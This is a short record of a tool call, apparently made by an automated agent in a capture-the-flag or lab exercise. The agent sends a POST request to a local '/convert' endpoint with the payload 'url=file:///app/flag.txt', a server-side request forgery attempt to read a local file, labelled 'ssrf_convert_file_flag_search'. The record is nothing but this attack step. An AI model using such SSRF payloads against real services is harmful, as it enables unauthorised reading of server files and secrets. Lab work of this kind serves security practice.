# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, fallback to finish if timeout","directly_call_identifier":"ssrf_convert_file_flag_search","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"https\": \"auto\", \"method\": \"POST\", \"post-params\": \"url=file:///app/flag.txt\", \"redirect-times\": 0, \"show-request\": \"yes\", \"timeout\": 10, \"url\": \"http://127.0.0.1:32838/convert\"}","next_movements":[{"id":"ssrf_convert_localhost_variant","op":"done"}]}
```

